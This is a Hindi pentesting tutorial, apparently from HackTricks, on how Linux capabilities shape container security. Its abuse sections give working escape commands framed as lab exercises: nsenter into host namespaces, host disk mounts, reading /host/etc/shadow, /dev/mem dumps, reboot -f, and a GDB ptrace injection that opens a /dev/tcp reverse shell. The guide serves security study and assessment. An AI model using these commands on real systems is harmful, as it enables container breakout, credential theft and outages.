# <span class="translation-source-anchor" id="containers-में-linux-capabilities"></span><span class="translation-source-anchor" id="linux-capabilities-in-containers"></span>कंटेनरों में Linux क्षमताएँ

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>अवलोकन

Linux क्षमताएँ कंटेनर सुरक्षा के सबसे महत्वपूर्ण पहलुओं में से एक हैं, क्योंकि वे एक सूक्ष्म लेकिन बुनियादी सवाल का जवाब देती हैं: **कंटेनर के भीतर "root" का वास्तव में क्या अर्थ है?** सामान्य Linux सिस्टम में, ऐतिहासिक रूप से UID 0 का अर्थ बहुत व्यापक विशेषाधिकारों का समूह होता था। आधुनिक कर्नेल में, इन विशेषाधिकारों को छोटी इकाइयों में बाँटा गया है, जिन्हें क्षमताएँ कहा जाता है। कोई प्रक्रिया root के रूप में चल सकती है, फिर भी उसमें कई शक्तिशाली कार्रवाइयों की अनुमति न हो सकती है, यदि संबंधित क्षमताएँ हटा दी गई हों। <sup>[[1]](#references)</sup>

कंटेनर इस अंतर पर बहुत अधिक निर्भर करते हैं। अनुकूलता या सरलता के लिए अब भी कई वर्कलोड कंटेनर के भीतर UID 0 के रूप में शुरू किए जाते हैं। क्षमताएँ हटाए बिना यह बेहद ख़तरनाक होगा। क्षमताएँ हटाने के बाद, कंटेनर में चल रही root प्रक्रिया कई सामान्य इन-कंटेनर कार्य कर सकती है, जबकि उसे कर्नेल की अधिक संवेदनशील कार्रवाइयों से रोका जा सकता है। इसीलिए, कंटेनर शेल में `uid=0(root)` दिखने का यह मतलब अपने-आप नहीं होता कि आप "होस्ट root" हैं या आपको "कर्नेल के व्यापक विशेषाधिकार" मिले हुए हैं। क्षमताओं के सेट तय करते हैं कि root पहचान वास्तव में कितनी शक्तिशाली है।

Linux क्षमताओं के पूरे संदर्भ और दुरुपयोग के कई उदाहरणों के लिए देखें:

{{#ref}}
../../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="operation"></span>कार्यप्रणाली

क्षमताओं को कई सेटों में ट्रैक किया जाता है, जिनमें permitted, effective, inheritable, ambient और bounding सेट शामिल हैं। कई कंटेनर आकलनों में, हर सेट के कर्नेल-स्तरीय सटीक अर्थों से ज़्यादा तत्काल अहमियत इस व्यावहारिक सवाल की होती है: **यह प्रक्रिया अभी किन विशेषाधिकार-प्राप्त कार्रवाइयों को सफलतापूर्वक कर सकती है, और भविष्य में विशेषाधिकार हासिल करने की कौन-सी संभावनाएँ अब भी मौजूद हैं?** <sup>[[1]](#references)</sup>

यह इसलिए मायने रखता है क्योंकि कंटेनर से बाहर निकलने की कई तकनीकें असल में क्षमता-संबंधी समस्याएँ होती हैं, जिन्हें कंटेनर-संबंधी समस्याओं के रूप में छिपाया जाता है। `CAP_SYS_ADMIN` वाला वर्कलोड कर्नेल की बहुत बड़ी मात्रा में ऐसी कार्यक्षमता तक पहुँच सकता है, जिसका उपयोग सामान्य कंटेनर root प्रक्रिया को नहीं करना चाहिए। `CAP_NET_ADMIN` वाला वर्कलोड और भी ख़तरनाक हो जाता है, यदि वह होस्ट का नेटवर्क नेमस्पेस भी साझा करता हो। `CAP_SYS_PTRACE` वाला वर्कलोड कहीं अधिक चिंताजनक हो जाता है, यदि होस्ट PID साझा करने के ज़रिए उसे होस्ट की प्रक्रियाएँ दिखाई दे सकती हों। Docker या Podman में यह `--pid=host` के रूप में दिख सकता है; Kubernetes में यह आम तौर पर `hostPID: true` के रूप में दिखता है।

दूसरे शब्दों में, क्षमता-सेट का मूल्यांकन अलग-थलग करके नहीं किया जा सकता। इसे नेमस्पेस, seccomp और MAC नीति के साथ मिलाकर देखना होगा।

## <span class="translation-source-anchor" id="lab"></span>लैब

कंटेनर के भीतर क्षमताओं की जाँच करने का एक सीधा तरीका है:

```bash
docker run --rm -it debian:stable-slim bash
apt-get update && apt-get install -y libcap2-bin
capsh --print
```

आप अधिक प्रतिबंधित कंटेनर की तुलना ऐसे कंटेनर से भी कर सकते हैं, जिसमें सभी क्षमताएँ जोड़ दी गई हों:

```bash
docker run --rm debian:stable-slim sh -c 'grep CapEff /proc/self/status'
docker run --rm --cap-add=ALL debian:stable-slim sh -c 'grep CapEff /proc/self/status'
```

संकीर्ण रूप से एक क्षमता जोड़ने का प्रभाव देखने के लिए, सब कुछ हटाकर केवल एक क्षमता वापस जोड़कर देखें:

```bash
docker run --rm --cap-drop=ALL --cap-add=NET_BIND_SERVICE debian:stable-slim sh -c 'grep CapEff /proc/self/status'
```

ये छोटे प्रयोग यह दिखाने में मदद करते हैं कि रनटाइम केवल "privileged" नाम के बूलियन को टॉगल नहीं करता। वह प्रक्रिया के लिए उपलब्ध वास्तविक विशेषाधिकार सतह को आकार देता है।

## <span class="translation-source-anchor" id="उचच-जोखिम-वाली-capabilities"></span><span class="translation-source-anchor" id="high-risk-capabilities"></span>उच्च-जोखिम वाली क्षमताएँ

क्षमताएँ एस्केप के साधन तभी बनती हैं, जब उनका संचालन **होस्ट-नियंत्रित संसाधन** तक पहुँचता है। बार-बार दिखने वाले उच्च-जोखिम संयोजन हैं:

- **`CAP_SYS_ADMIN`** के साथ होस्ट PID, ब्लॉक डिवाइस या लिखने योग्य कर्नेल-नियंत्रण पथ। लक्ष्य माउंट नेमस्पेस में शामिल होने के लिए `CAP_SYS_CHROOT` भी आवश्यक है; ब्लॉक-आधारित फ़ाइल सिस्टम माउंट करने के लिए आरंभिक यूज़र नेमस्पेस में `CAP_SYS_ADMIN` आवश्यक है।
- **`CAP_SYS_PTRACE`** के साथ होस्ट PID की दृश्यता और अटैच किया जा सकने वाला होस्ट प्रोसेस। ptrace इंजेक्शन के लिए `CAP_SYS_ADMIN` आवश्यक नहीं है।
- **`CAP_DAC_OVERRIDE` या `CAP_DAC_READ_SEARCH`** के साथ पहुँच योग्य होस्ट फ़ाइल सिस्टम। ये क्षमताएँ अलग-अलग DAC जाँचों को बायपास करती हैं, लेकिन होस्ट फ़ाइल सिस्टम का दृश्य नहीं बनातीं।
- आरंभिक यूज़र नेमस्पेस में **`CAP_SYS_MODULE`** के साथ स्वीकृत, कर्नेल-संगत मॉड्यूल। सामान्य Linux कंटेनर नोड के कर्नेल को साझा करते हैं; VM या यूज़रस्पेस-कर्नेल रनटाइम इस सीमा को बदल देते हैं।
- आरंभिक यूज़र नेमस्पेस में **`CAP_MKNOD`** के साथ ऐसा वास्तविक होस्ट डिवाइस, जिसकी डिवाइस cgroup पहले से अनुमति देती हो। नोड बनाने से डिवाइस cgroup बायपास नहीं होती।
- **`CAP_SYS_RAWIO`** के साथ उजागर और उपयोग योग्य मेमोरी, I/O-पोर्ट, PCI या डिवाइस-नियंत्रण इंटरफ़ेस।
- होस्ट को रीबूट करने के लिए आरंभिक PID नेमस्पेस में **`CAP_SYS_BOOT`** , या कर्नेल बदलने के लिए उपयोग योग्य और अनुमत kexec पथ।
- नोड की नेटवर्क स्थिति को सीधे नियंत्रित करने के लिए होस्ट नेटवर्क नेमस्पेस में **`CAP_NET_ADMIN`**। **`CAP_NET_RAW`** प्रोटोकॉल-विशिष्ट एस्केप में भूमिका निभा सकता है, लेकिन केवल रॉ सॉकेट से नोड का शेल नहीं मिलता।

`CAP_SYS_CHROOT` को जानबूझकर अकेली एस्केप क्षमता के रूप में सूचीबद्ध नहीं किया गया है। माउंट-नेमस्पेस `setns()` के लिए इसकी आवश्यकता हो सकती है और यह पहले से पहुँच योग्य होस्ट ट्री का उपयोग आसान बना सकता है, लेकिन केवल `chroot()` न तो उस ट्री को उजागर करता है, न ही फ़ाइल सिस्टम की नई अनुमतियाँ देता है। इसी तरह, `CAP_BPF` और `CAP_PERFMON` शक्तिशाली टेलीमेट्री और कर्नेल अटैक-सतह तक पहुँच देते हैं, लेकिन अलग से कर्नेल की कोई खामी न हो, तो इनके सामान्य संचालन कंटेनर से बाहर निकलने का सामान्य तरीका नहीं हैं।

## <span class="translation-source-anchor" id="runtime-में-उपयोग"></span><span class="translation-source-anchor" id="runtime-usage"></span>रनटाइम में उपयोग

Docker, Podman, containerd-आधारित स्टैक और CRI-O सभी क्षमता नियंत्रण का उपयोग करते हैं, लेकिन इनके डिफ़ॉल्ट और प्रबंधन इंटरफ़ेस अलग-अलग हैं। Docker इन्हें सीधे `--cap-drop` और `--cap-add` जैसे फ़्लैग के ज़रिए उपलब्ध कराता है। Podman ऐसे ही नियंत्रण उपलब्ध कराता है और अतिरिक्त सुरक्षा परत के रूप में अक्सर इन्हें रूटलेस निष्पादन के साथ जोड़ता है। Kubernetes, Pod या कंटेनर के `securityContext` के ज़रिए क्षमता जोड़ने और हटाने के विकल्प देता है; निचले स्तर के रनटाइम परिणामी सेट को OCI रनटाइम कॉन्फ़िगरेशन में व्यक्त करते हैं। LXC और Incus जैसे सिस्टम-कंटेनर परिवेश भी क्षमता नियंत्रण पर निर्भर करते हैं, लेकिन होस्ट के साथ उनका व्यापक एकीकरण ऑपरेटरों को डिफ़ॉल्ट ढील देने के लिए उतना उकसा सकता है, जितना वे किसी एप्लिकेशन कंटेनर के लिए नहीं देते। <sup>[[2]](#references)</sup> <sup>[[3]](#references)</sup> <sup>[[4]](#references)</sup> <sup>[[5]](#references)</sup> <sup>[[6]](#references)</sup>

इन सभी पर एक ही सिद्धांत लागू होता है: किसी क्षमता को तकनीकी रूप से देना संभव है, इसका अर्थ यह नहीं कि उसे देना भी चाहिए। वास्तविक दुनिया की कई घटनाएँ तब शुरू होती हैं, जब सख़्त कॉन्फ़िगरेशन में वर्कलोड विफल होने पर टीम को तुरंत उपाय चाहिए होता है और ऑपरेटर बस इसी कारण कोई क्षमता जोड़ देता है।

## <span class="translation-source-anchor" id="misconfigurations"></span>ग़लत कॉन्फ़िगरेशन

सबसे स्पष्ट गलती Docker/Podman-शैली के CLI में **`--cap-add=ALL`** है, लेकिन गलती केवल यही नहीं है। व्यवहार में, इससे भी आम समस्या यह है कि “एप्लिकेशन को चलाने” के लिए `CAP_SYS_ADMIN` जैसी एक या दो बेहद शक्तिशाली क्षमताएँ दे दी जाती हैं, बिना नेमस्पेस, seccomp और माउंट से जुड़े प्रभावों को समझे। एक और आम विफलता का कारण अतिरिक्त क्षमताओं को होस्ट नेमस्पेस साझा करने के साथ जोड़ना है। Docker या Podman में यह `--pid=host`, `--network=host` या `--userns=host` के रूप में दिख सकता है; Kubernetes में इसके समकक्ष जोखिम आम तौर पर वर्कलोड सेटिंग्स, जैसे `hostPID: true` या `hostNetwork: true`, के माध्यम से सामने आते हैं। इनमें से हर संयोजन बदल देता है कि क्षमता वास्तव में किन चीज़ों को प्रभावित कर सकती है।

अक्सर प्रशासक यह मानते हैं कि चूँकि कोई वर्कलोड पूरी तरह `--privileged` नहीं है, इसलिए उस पर अब भी सार्थक सीमाएँ लागू हैं। कभी-कभी यह सच होता है, लेकिन कभी-कभी उसकी वास्तविक सुरक्षा-स्थिति पहले ही इतनी हद तक privileged जैसी हो चुकी होती है कि व्यावहारिक रूप से यह अंतर मायने नहीं रखता।

## <span class="translation-source-anchor" id="abuse"></span>दुरुपयोग

प्रभावी सेट, उपयोगकर्ता-नेमस्पेस मैपिंग, seccomp की स्थिति, नेमस्पेस, माउंट और डिवाइस दर्ज करके शुरुआत करें। इस संदर्भ के बिना किसी क्षमता का नाम यह साबित नहीं करता कि कंटेनर से बाहर निकलना संभव है:

```bash
capsh --print
grep -E 'Cap(Inh|Prm|Eff|Bnd|Amb)|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map /proc/self/gid_map
ls -l /proc/self/ns
findmnt
```

### <span class="translation-source-anchor" id="cap_sys_admin-namespaces-और-block-devices"></span><span class="translation-source-anchor" id="cap_sys_admin-namespaces-and-block-devices"></span>`CAP_SYS_ADMIN`: नेमस्पेस और ब्लॉक डिवाइस

होस्ट PID दिखाई देने पर, `CAP_SYS_ADMIN` से होस्ट नेमस्पेस में प्रवेश किया जा सकता है। माउंट-नेमस्पेस ऑपरेशन के लिए कॉलर के उपयोगकर्ता नेमस्पेस में `CAP_SYS_CHROOT` भी आवश्यक है।

**क्षमता और प्रतिबंधों की जाँच करें:**

```bash
capsh --print | grep -E 'cap_sys_admin|cap_sys_chroot'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map /proc/self/gid_map
```

**लक्ष्य की सूची बनाएँ:** कंटेनर/Pod कॉन्फ़िगरेशन या होस्ट प्रोसेस की स्पष्ट रूप से पहचानी जा सकने वाली सूची से होस्ट PID साझा होने की पुष्टि करें, फिर लक्ष्य नेमस्पेस की जाँच करें। निजी PID नेमस्पेस में भी स्थानीय PID 1 होता है, इसलिए उसकी मौजूदगी अकेले होस्ट PID साझा होने का प्रमाण नहीं है।

```bash
ps -eo pid,user,comm,args
target_pid=1
tr '\0' ' ' <"/proc/${target_pid}/cmdline"; echo
ls -l "/proc/${target_pid}/ns/"{mnt,pid,net,ipc,uts,user}
```

**नेमस्पेस वाले रास्ते का उपयोग करें:**

```bash
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/sh
id
findmnt /
```

लक्ष्यों के स्वामी उपयोगकर्ता नेमस्पेस में क्षमता-जाँच सफल होनी चाहिए। `--pid=host` या Kubernetes का `hostPID: true` दृश्यता देता है; यह क्षमताएँ नहीं देता।

वैकल्पिक ब्लॉक-डिवाइस रास्ते के लिए, उम्मीदवारों की **सूची बनाएँ** , फिर पहले सत्यापित उम्मीदवार को केवल-पढ़ने के लिए माउंट करके सुलभ फ़ाइल सिस्टम का **उपयोग करें** :

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/vda1  # Replace with the validated candidate.
mkdir -p /mnt/hostdisk
mount -o ro "${node_root_device}" /mnt/hostdisk
cat /mnt/hostdisk/etc/hostname
umount /mnt/hostdisk
```

डिवाइस नोड का मौजूद होना और डिवाइस cgroup द्वारा उसकी अनुमति होना ज़रूरी है; ब्लॉक फ़ाइल सिस्टम माउंट करने के लिए शुरुआती उपयोगकर्ता नेमस्पेस में `CAP_SYS_ADMIN` चाहिए। `/host` पर पहले से bind-mount किया गया होस्ट रूट, `CAP_SYS_ADMIN` के **बिना** ही होस्ट तक पहुँच देता है; `chroot /host` केवल सुविधा के लिए है और इसके लिए अलग से `CAP_SYS_CHROOT` चाहिए।

### <span class="translation-source-anchor" id="पहुँच-योगय-host-root-सीधे-filesystem-से-execution"></span><span class="translation-source-anchor" id="reachable-host-root-direct-filesystem-execution"></span>सुलभ होस्ट रूट: फ़ाइल सिस्टम पर सीधे काम करना

यदि होस्ट रूट पहले से `/host` पर माउंट है, तो पहले माउंट की पुष्टि करें और फिर मौजूदा पहुँच का सीधे उपयोग करें। यह रास्ता `CAP_SYS_ADMIN` पर निर्भर नहीं करता:

```bash
findmnt -T /host -o TARGET,SOURCE,FSTYPE,OPTIONS
ls -la /host
chroot /host /bin/bash
```

यदि `chroot()` उपलब्ध नहीं है, लेकिन होस्ट बाइनरी कंटेनर के आर्किटेक्चर और लोडर के अनुकूल है, तो अक्सर उसे माउंट किए गए ट्री के ज़रिए सीधे चलाया जा सकता है:

```bash
/host/bin/bash -p
export PATH=/host/usr/sbin:/host/usr/bin:/host/sbin:/host/bin:$PATH
```

`/host` के भीतर सीधे पढ़ना और लिखना पहले से ही होस्ट फ़ाइल सिस्टम पर नियंत्रण हासिल करना है। `chroot()` या होस्ट बाइनरी चलाने से बस यह पहुँच अधिक सुविधाजनक होती है; इनमें से कोई भी ऑपरेशन होस्ट माउंट नहीं बनाता या केवल-पढ़ने के लिए माउंट अथवा MAC नीति को दरकिनार नहीं करता।

### <span class="translation-source-anchor" id="cap_sys_ptrace-host-process-injection"></span>`CAP_SYS_PTRACE`: होस्ट प्रोसेस में कोड डालना

होस्ट PID दिखाई देने और लक्ष्य के उपयोगकर्ता नेमस्पेस में `CAP_SYS_PTRACE` होने पर, GDB किसी स्वीकृत होस्ट प्रोसेस से `system()` कॉल करवा सकता है। `CAP_SYS_ADMIN` की आवश्यकता नहीं है।

**क्षमता और अटैचमेंट नियंत्रणों की जाँच करें:**

```bash
capsh --print | grep cap_sys_ptrace
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null
```

**सूची बनाएँ और ऐसा लक्ष्य चुनें जिसे हटाया जा सके:** कॉन्फ़िगरेशन या नोड पर प्रोसेस की स्पष्ट रूप से पहचानी जा सकने वाली सूची से होस्ट PID साझा होने की पुष्टि करें; कभी भी PID 1 या किसी महत्वपूर्ण डेमन को न चुनें।

```bash
ps -eo pid,user,comm,args
target_pid=<approved-lab-process-pid>
readlink "/proc/${target_pid}/exe"
grep -E '^(Name|Uid|Gid|TracerPid|NoNewPrivs|Seccomp):' \
  "/proc/${target_pid}/status"
```

**चुने गए प्रोसेस का उपयोग करें:**

```bash
# On a reachable assessment system:
nc -lvnp 4444

# In the container:
callback_ip=192.0.2.10
callback_port=4444
gdb -q -nx -batch -p "${target_pid}" \
  -ex "call (int) system(\"bash -c 'bash -i >& /dev/tcp/${callback_ip}/${callback_port} 0>&1'\")" \
  -ex detach
```

लक्ष्य को अटैच किया जा सकना चाहिए और उसमें उपयोग योग्य `system()` प्रतीक तथा Bash पेलोड पथ होना चाहिए। Yama, नॉन-डंपेबल स्थिति, seccomp, यूज़र नेमस्पेस और MAC नीति इस शृंखला को रोक सकते हैं। GDB अटैच रहने तक लक्ष्य को रोक देता है, इसलिए केवल ऐसे लैब प्रोसेस का उपयोग करें जिसे हटाया जा सके।

### <span class="translation-source-anchor" id="cap_dac_override-और-cap_dac_read_search-सुरकषित-host-files"></span><span class="translation-source-anchor" id="cap_dac_override-and-cap_dac_read_search-protected-host-files"></span>`CAP_DAC_OVERRIDE` और `CAP_DAC_READ_SEARCH`: संरक्षित होस्ट फ़ाइलें

ये क्षमताएँ होस्ट फ़ाइल सिस्टम तक पहुँच नहीं देतीं। यदि `/host` पहले से होस्ट माउंट है, तो `CAP_DAC_READ_SEARCH` पढ़ने/खोजने की DAC जाँचों को बायपास कर सकता है और `CAP_DAC_OVERRIDE` इसके अतिरिक्त सामान्य लेखन जाँचों को भी बायपास कर सकता है:

**क्षमताओं की जाँच करें:**

```bash
capsh --print | grep -E 'cap_dac_override|cap_dac_read_search'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
```

**उपलब्ध होस्ट फ़ाइल सिस्टम और लक्ष्य अनुमतियों की सूची बनाएँ:**

```bash
findmnt -T /host -o TARGET,SOURCE,FSTYPE,OPTIONS
stat -c 'owner=%u:%g mode=%A path=%n' \
  /host/etc/shadow /host/root /host/var/lib/kubelet 2>/dev/null
find /host/var/lib/kubelet -maxdepth 3 -type f -readable -ls 2>/dev/null | head
```

**पढ़ने और लिखने के बायपास का परीक्षण करें** ऐसे लैब में जिसे हटाया जा सके:

```bash
head -n 1 /host/etc/shadow
printf 'DAC proof from uid=%s\n' "$(id -u)" >/host/root/ht-dac-proof
rm /host/root/ht-dac-proof
```

केवल-पढ़ने योग्य माउंट और LSM नियम फिर भी लागू रहते हैं। `CAP_DAC_READ_SEARCH` `open_by_handle_at()` की भी अनुमति देता है, लेकिन Shocker जैसा ब्रेकआउट करने के लिए उसी अंतर्निहित फ़ाइल सिस्टम का माउंट फ़ाइल डिस्क्रिप्टर भी चाहिए, मान्य या खोजे जा सकने वाले हैंडल, संगत फ़ाइल सिस्टम/स्टोरेज लेआउट और ऐसा रनटाइम या LSM अवरोध न होना भी ज़रूरी है। यह माउंट नेमस्पेस के बाहर मौजूद हर फ़ाइल सिस्टम तक मनमानी पहुँच नहीं देता।

### <span class="translation-source-anchor" id="cap_sys_module-साझा-kernel-में-execution"></span><span class="translation-source-anchor" id="cap_sys_module-shared-kernel-execution"></span>`CAP_SYS_MODULE`: साझा कर्नेल में निष्पादन

सामान्य Linux कंटेनर में स्वीकृत मॉड्यूल साझा होस्ट कर्नेल में चलता है।

**क्षमता और यूज़र नेमस्पेस का दायरा जाँचें:**

```bash
capsh --print | grep cap_sys_module
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**मॉड्यूल लोड करने की पूर्वापेक्षाओं की सूची बनाएँ:**

```bash
uname -r
cat /proc/sys/kernel/modules_disabled
cat /sys/kernel/security/lockdown 2>/dev/null
grep -E 'CONFIG_MODULES=|CONFIG_MODULE_SIG(_FORCE)?=' \
  "/boot/config-$(uname -r)" 2>/dev/null
modinfo /lab/ht-proof.ko
```

**केवल संगत, पहले से समीक्षित प्रूफ़ मॉड्यूल के साथ ऐसे नोड पर शोषण करें जिसे हटाया जा सके:**

```bash
insmod /lab/ht-proof.ko
grep '^ht_proof ' /proc/modules
rmmod ht_proof
```

यह क्षमता शुरुआती यूज़र नेमस्पेस में प्रभावी होनी चाहिए। कर्नेल संस्करण और कॉन्फ़िगरेशन, मॉड्यूल हस्ताक्षर, लॉकडाउन, seccomp और LSM नीति को लोड की अनुमति देनी होगी। Kata, gVisor, Hyper-V आइसोलेशन और इसी तरह के रनटाइम उस कर्नेल सीमा को बदल देते हैं जहाँ तक वर्कलोड पहुँचता है।

### <span class="translation-source-anchor" id="cap_mknod-एक-अनुमत-device-handle-बनाएँ"></span><span class="translation-source-anchor" id="cap_mknod-create-a-permitted-device-handle"></span>`CAP_MKNOD`: अनुमत डिवाइस हैंडल बनाएँ

`CAP_MKNOD` डिवाइस नोड बनाता है, लेकिन डिवाइस cgroup को बायपास नहीं करता। डिवाइस बनाना नेमस्पेस में सीमित नहीं है, इसलिए यह क्षमता शुरुआती यूज़र नेमस्पेस में प्रभावी होनी चाहिए।

**क्षमता और यूज़र नेमस्पेस का दायरा जाँचें:**

```bash
capsh --print | grep cap_mknod
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**वास्तविक डिवाइसों, उनके major/minor नंबरों और दिखने वाली किसी भी cgroup-v1 अनुमति-सूची की सूची बनाएँ:**

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS 2>/dev/null
for device_file in /sys/class/block/*/dev; do
  printf '%s %s\n' "${device_file}" "$(cat "${device_file}")"
done
cat /sys/fs/cgroup/devices/devices.list 2>/dev/null
```

**मान्य ext-परिवार के संभावित डिवाइस को केवल-पढ़ने योग्य तरीके से जाँचें:**

```bash
node_block_name=vda1                       # Replace with the validated candidate.
device_numbers=$(cat "/sys/class/block/${node_block_name}/dev")
device_major=${device_numbers%:*}
device_minor=${device_numbers#*:}
mknod /dev/ht-node-root b "${device_major}" "${device_minor}"
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

अन्य फ़ाइल सिस्टम के लिए उनसे मेल खाने वाला केवल-पढ़ने योग्य टूल चाहिए; डिवाइस को माउंट करने के लिए `CAP_SYS_ADMIN` भी चाहिए। बनाई गई नोड को खोलते समय `Operation not permitted` का अर्थ आम तौर पर यह होता है कि डिवाइस cgroup अब भी उसे रोक रहा है। cgroup v2 में डिवाइस पहुँच आम तौर पर BPF के ज़रिए लागू की जाती है और `devices.list` फ़ाइल मौजूद नहीं होती, इसलिए सफलतापूर्वक खुलना निर्णायक परीक्षण है।

### <span class="translation-source-anchor" id="cap_sys_rawio-exposed-raw-io-interface"></span>`CAP_SYS_RAWIO`: उपलब्ध रॉ-I/O इंटरफ़ेस

कोई पोर्टेबल, सामान्य पेलोड नहीं है: मान्य पते और प्रभाव हार्डवेयर तथा कर्नेल कॉन्फ़िगरेशन पर निर्भर करते हैं।

**क्षमता और उपयोगकर्ता-नेमस्पेस का दायरा जाँचें:**

```bash
capsh --print | grep cap_sys_rawio
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**उपलब्ध कच्चे इंटरफ़ेस, हार्डवेयर और ड्राइवरों की सूची बनाएँ:**

```bash
ls -l /dev/mem /dev/port 2>/dev/null
lspci -nnk 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

**पहचाने गए डिवाइस और पता-सीमा के लिए स्वीकृत प्रमाण के साथ ही एक्सप्लॉइट करें।** यदि `/dev/mem` लैब द्वारा स्वीकृत इंटरफ़ेस है, तो यह टेम्पलेट उसकी सामग्री प्रिंट किए बिना नोड-मेमोरी के खुलासे को प्रमाणित करता है:

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

पता लैब के हार्डवेयर मैप से लेना चाहिए, क्योंकि कुछ MMIO क्षेत्रों को पढ़ने से अनचाहे प्रभाव हो सकते हैं। मेमोरी में लिखने का कोई सामान्य कमांड भ्रामक और असुरक्षित होगा: एक ही पता किसी मशीन पर निष्क्रिय हो सकता है, जबकि दूसरी पर हार्डवेयर या कर्नेल मेमोरी नियंत्रित कर सकता है। डिवाइस cgroups, फ़ाइलसिस्टम अनुमतियाँ, सख्त `/dev/mem` नीति, कर्नेल लॉकडाउन, वर्चुअलाइज़ेशन और LSM नीतियाँ अक्सर उपयोगी पहुँच रोकती हैं।

### <span class="translation-source-anchor" id="cap_sys_boot-namespace-reboot-या-kernel-replacement"></span><span class="translation-source-anchor" id="cap_sys_boot-namespace-reboot-or-kernel-replacement"></span>`CAP_SYS_BOOT`: नेमस्पेस रीबूट या कर्नेल बदलना

निजी PID नेमस्पेस में, `reboot()` होस्ट को रीबूट करने के बजाय उस नेमस्पेस की init प्रक्रिया को समाप्त करता है। इसलिए होस्ट रीबूट को प्रभावित करने के लिए आरंभिक PID नेमस्पेस की आवश्यकता होती है, जो आम तौर पर होस्ट PID साझा करने से मिलता है। kexec पथ के लिए संगत कर्नेल इमेज और अनुमति देने वाली लॉकडाउन/हस्ताक्षर नीति भी आवश्यक है:

**क्षमता जाँचें:**

```bash
capsh --print | grep cap_sys_boot
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**PID-नेमस्पेस और kexec की पूर्व-आवश्यकताएँ सूचीबद्ध करें:** वर्कलोड कॉन्फ़िगरेशन से होस्ट PID साझा होना सुनिश्चित करें, क्योंकि PID नेमस्पेस का लिंक अकेले यह नहीं बताता कि वह नोड का आरंभिक नेमस्पेस है या नहीं।

```bash
ps -p 1 -o pid,user,comm,args
readlink /proc/self/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

**केवल तभी एक्सप्लॉइट करें जब डिस्पोज़ेबल लैब नोड को रीबूट करना अभ्यास का स्पष्ट हिस्सा हो:**

```bash
sync
reboot -f
```

केवल क्षमता प्रमाणित करने के लिए साझा नोड पर वह कमांड न चलाएँ और न ही कर्नेल लोड करें। निजी PID नेमस्पेस में यह केवल उसी नेमस्पेस की init प्रक्रिया को समाप्त करता है और होस्ट पर प्रभाव सिद्ध नहीं करता।

### <span class="translation-source-anchor" id="cap_net_admin-और-cap_net_raw-host-network-paths"></span><span class="translation-source-anchor" id="cap_net_admin-and-cap_net_raw-host-network-paths"></span>`CAP_NET_ADMIN` और `CAP_NET_RAW`: होस्ट नेटवर्क पथ

`CAP_NET_ADMIN` केवल मौजूदा नेटवर्क नेमस्पेस को प्रभावित करता है।

**क्षमताएँ और प्रतिबंध जाँचें:**

```bash
capsh --print | grep -E 'cap_net_admin|cap_net_raw'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
```

**मौजूदा नेटवर्क की सूची बनाएँ और वर्कलोड कॉन्फ़िगरेशन से होस्ट नेटवर्किंग की पुष्टि करें:**

```bash
readlink /proc/self/ns/net
ip -brief address
ip route
nft list ruleset 2>/dev/null || iptables-save 2>/dev/null
```

**`CAP_NET_ADMIN` को ऐसे परखें कि बदलाव वापस लिए जा सकें:** होस्ट नेटवर्किंग के साथ, अस्थायी इंटरफ़ेस नोड का इंटरफ़ेस होता है।

```bash
ip link add ht-net-admin-proof type dummy
ip addr add 192.0.2.1/32 dev ht-net-admin-proof
ip link set ht-net-admin-proof up
ip -brief addr show ht-net-admin-proof
ip link delete ht-net-admin-proof
```

`CAP_NET_RAW` RAW और PACKET सॉकेट की अनुमति देता है, लेकिन यह होस्ट शेल पाने का कोई सामान्य तरीका नहीं है। दस्तावेज़ीकृत GCE श्रृंखला की **सूची बनाने** के लिए, मेटाडेटा रूट जाँचें और पता लगाएँ कि अतिथि-एजेंट का अनएन्क्रिप्टेड ट्रैफ़िक देखा जा सकता है या नहीं:

```bash
ip route get 169.254.169.254
tcpdump -ni any -c 20 'host 169.254.169.254'
```

यदि संबंधित पूर्व-आवश्यकताएँ पूरी होती हैं, तो [GCP - Network Docker Escape](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html) में दस्तावेज़ीकृत पर्यावरण-विशिष्ट श्रृंखला का **एक्सप्लॉइट करें** : अनुरोध और सीक्वेंस की स्थिति कैप्चर करें, SSH कुंजी वाला जाली मेटाडेटा प्रतिसाद इंजेक्ट करें, फिर होस्ट पहुँच की पुष्टि करें। इस श्रृंखला के लिए root, होस्ट नेटवर्किंग, `CAP_NET_ADMIN`, `CAP_NET_RAW`, अनएन्क्रिप्टेड GCE मेटाडेटा ट्रैफ़िक और रेस की जा सकने वाली अतिथि-एजेंट अनुरोध की आवश्यकता थी; आधुनिक ट्रांसपोर्ट या एजेंट का व्यवहार इसे विफल कर सकता है।

